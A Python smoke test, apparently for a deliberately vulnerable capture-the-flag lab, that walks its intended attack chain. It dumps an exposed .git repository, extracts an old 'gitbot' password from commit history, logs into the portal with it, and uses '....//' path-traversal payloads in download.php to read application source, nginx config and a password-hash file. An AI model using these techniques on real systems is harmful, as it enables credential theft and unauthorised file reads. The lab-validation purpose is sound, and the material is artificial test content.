import http.cookiejar
import os
import re
import subprocess
import tempfile
import urllib.error
import urllib.parse
import urllib.request

BASE = os.environ.get("VARIATYPE_BASE", "http://127.0.0.1:18080")
PORTAL_BASE = os.environ.get("VARIATYPE_PORTAL_BASE", "http://portal.variatype.test:18080")
jar = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))


def request(host, path, data=None):
    headers = {"Host": host}
    payload = None if data is None else urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(BASE + path, data=payload, headers=headers)
    return opener.open(req, timeout=10).read()


for path in ("/", "/services", "/tools/variable-font-generator"):
    body = request("variatype.test", path)
    assert len(body) > 200, path

portal = request("portal.variatype.test", "/")
assert b"Internal Validation Portal" in portal
head = request("portal.variatype.test", "/.git/HEAD")
assert b"ref: refs/heads/master" in head
ref = request("portal.variatype.test", "/.git/refs/heads/master")
assert len(ref.strip()) == 40

with tempfile.TemporaryDirectory(prefix="variatype-portal-git-") as tmp:
    repo = os.path.join(tmp, "portal-source")
    clone = subprocess.run(
        ["git", "clone", f"{PORTAL_BASE}/.git", repo],
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        timeout=45,
        env={**os.environ, "GIT_TERMINAL_PROMPT": "0"},
    )
    assert clone.returncode == 0, clone.stdout
    history = subprocess.check_output(
        ["git", "-C", repo, "log", "--all", "-p", "--", "auth.php"],
        text=True,
        stderr=subprocess.STDOUT,
        timeout=20,
    )
    match = re.search(r"['\"]gitbot['\"]\s*=>\s*['\"]([^'\"]+)['\"]", history)
    assert match, "Git history did not contain the historical portal credential"
    password = match.group(1)
    current_auth = subprocess.check_output(
        ["git", "-C", repo, "show", "HEAD:auth.php"],
        text=True,
        stderr=subprocess.STDOUT,
    )
    assert password not in current_auth, "Current auth.php still contains the historical password"
    current_index = subprocess.check_output(
        ["git", "-C", repo, "show", "HEAD:index.php"],
        text=True,
        stderr=subprocess.STDOUT,
    )
    assert "password_verify($password, $USERS[$username])" in current_index
    assert "hash_equals(" not in current_index

request("portal.variatype.test", "/", {"username": "gitbot", "password": password})
dashboard = request("portal.variatype.test", "/dashboard.php")
assert b"Welcome" in dashboard and b"gitbot" in dashboard
assert b"Available deliveries" in dashboard and b"Pending validation" in dashboard
files_page = request("portal.variatype.test", "/files.php")
assert b"Project deliveries" in files_page
if os.environ.get("EXPECT_GENERATED_DELIVERY") == "1":
    assert b"variabype_" in files_page, "normal generated font delivery disappeared during scheduled validation"
    assert b"validation-job.zip" not in files_page, "scheduled validation left its input archive in the delivery queue"

traversal = "....//....//....//....//....//opt/variatype/app.py"
source = request(
    "portal.variatype.test",
    "/download.php?" + urllib.parse.urlencode({"f": traversal}),
)
assert b"subprocess.run" in source and b"fonttools" in source

nginx_traversal = "....//....//....//....//....//etc/nginx/sites-available/default"
nginx_config = request(
    "portal.variatype.test",
    "/download.php?" + urllib.parse.urlencode({"f": nginx_traversal}),
)
assert b"root /var/www/portal.variatype.test/public;" in nginx_config

portal_hash = request(
    "portal.variatype.test",
    "/download.php?" + urllib.parse.urlencode({"f": "....//....//....//....//....//etc/variatype/portal-users.php"}),
)
assert b"$2y$12$" in portal_hash and password.encode() not in portal_hash

for hidden_path in (
    "....//....//....//....//....//opt/variatype/tests/player_e2e.py",
    "....//....//....//....//....//opt/variatype/SOURCE-LOCK.txt",
):
    try:
        request(
            "portal.variatype.test",
            "/download.php?" + urllib.parse.urlencode({"f": hidden_path}),
        )
    except urllib.error.HTTPError as error:
        assert error.code == 404, (hidden_path, error.code)
    else:
        raise AssertionError(f"Build/review-only file is exposed: {hidden_path}")

print("VariaType ordinary Web, Git history, portal login and file-read smoke: PASS")
